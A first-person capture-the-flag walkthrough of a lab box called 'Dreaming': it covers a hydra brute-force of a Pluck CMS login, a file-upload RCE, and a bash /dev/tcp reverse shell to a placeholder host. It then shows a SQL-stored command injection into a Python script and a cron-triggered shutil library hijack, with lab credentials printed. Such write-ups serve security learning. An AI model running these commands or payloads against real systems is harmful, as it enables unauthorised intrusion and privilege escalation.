Woah another Challenge completed, this also teachs me a lot things, Slowly but gradually I'm grasping the concept of CTF challenges and how they are desinged. So let's dive into the walkthrough

### **Flag - 1**

as usual we started with nmap scan of our target and found 2 open ports, 

> 22, 80
> 

As port 80(HTTP port) is open, we opened website in browser and got default page, so we did directory enumeration

```bash
feroxbuster -u <url> -w <wordlist> --scan-dir-listing
```

where we find a app directory, which has the pluck cms login page, 

We used hydra to brute-force password 

First,

we tried a random password, and fetched the POST request data and response data, with all the data, we crafted a hydra brute-forcing commad

```bash
hydra -l "" -P /home/kishore/wordlists/SecLists-master/Passwords/Leaked-Databases/rockyou.txt 10.49.186.9 http-post-form "/app/pluck-4.7.13/login.php:cont1=^PASS^&bogus=&submit=Log+in:F=Password incorrect." -t 1 -V -c 5
```

Hydra to brute-force website login

- `-l` : stationary username
- `-P` : brute-force with wordlist
- `IP` : url or ip
- `http-post-form` : set the hydra to send form data in a post request
- `<path/to/login>:<post_data-password:^PASS^>:F=<wrong-reponse>`
- `-t <threads>` : concurrent threads
- `-V` : sets verbose
- `-c <number>` : sets how limit of the tries.

and found the password -

```bash
password
```

we logined into the website, didn’t find any useful information, 

Then searched for any exploits available for this cms and found a exploit -

 https://www.exploit-db.com/exploits/49909

This exploit uses Insecure File Upload vulnerability to achieve RCE(Remote Code Execution)

after successful exploitation, we got a webshell with shell of user - 

```bash
www-data
```

we set up a reverse-shell from the web-shell to our shell  throught Netcat

```bash
nc -nvlp 8000 #attack machine
```

```bash
bash -c 'bash -i >& /dev/tcp/yourip/4444 0>&1' #webshell
```

and scanned the file system to find files in /opt - `test.py` and `getDreams.py`

 where we found the password for the user `lucien` in `test.py`, which is the answer for the flag-1

```bash
lucien : HeyLucien#@1999!
```

### **Flag - 2**

After we logged into the user lucien, we ran PEASS-ng and found 2 important pieces of information

there is a bash_history present for the user lucien and a sudo config

**Bash_history -** 

![](images/Pasted%20image%2020261221120813.png)

with this evidence, we know the user lucien can access mysql DB, which reveals

![](images/Pasted%20image%2020261221120827.png)

**sudo config -**

lucien sudo config lets the user to  run python3 and  python script present in death’s home dir without the death user password.

![](images/Pasted%20image%2020261221120835.png)

User lucien can also see a copy of getDreams.py code in /opt - 

![](images/Pasted%20image%2020261221120841.png)

getDreams.py script runs a query to fetch values from library table and pass the output from the query into subprocess library, which is printed into the terminal. 

here subprocess library runs a command directly on the OS, so we can perform command injection.

we can inject cat command to cat the `getflag.txt`

```sql
INSERT INTO library VALUES ('flag', ';cat /home/death/getflag.txt');
```

![](images/Pasted%20image%2020261221120900.png)

After the command is injected into sql db, we will invoke the python script which executes our command and output the flag - 

![](images/Pasted%20image%2020261221120906.png)

After finding the flag,

we tried to cat the getDreams.py present in the death home dir, we get the sql password of the user Death, which is the same password for the user death

![](images/Pasted%20image%2020261221120918.png)

```sql
death : !mementoMORI666!
```

### **Flag - 3**

with this credentials, we can login to the user death 

After logging in, did recon by using - PEASS-ng, and found the user death have write access to a python library - shutil.

After that we also found that there are 3 files present in the home directory of user - morpheus

when we read those files - 

![](images/Pasted%20image%2020261221120933.png)

we learned that a backup python script uses a shutil library, as we have the write access to that specific library, we can perform command injection

Next we need to determine, whether a cron job is invoking this backup python script. We determined this with the help of the tool - pspy

![](images/Pasted%20image%2020261221121012.png)

The last steps is modify the shutil to perform our desired action -

![](images/Pasted%20image%2020261221121019.png)

our modified library - copies the text from the file - morpheus_flag.txt into flag.txt present in the home dir of the user death.

with all these steps performed, we need to wait for the cron job to get called, when the cron job is called, the morpheus flag is copied to our file 

![](images/Pasted%20image%2020261221121031.png)

With all these 3 flags, the Dreaming Room is completed.
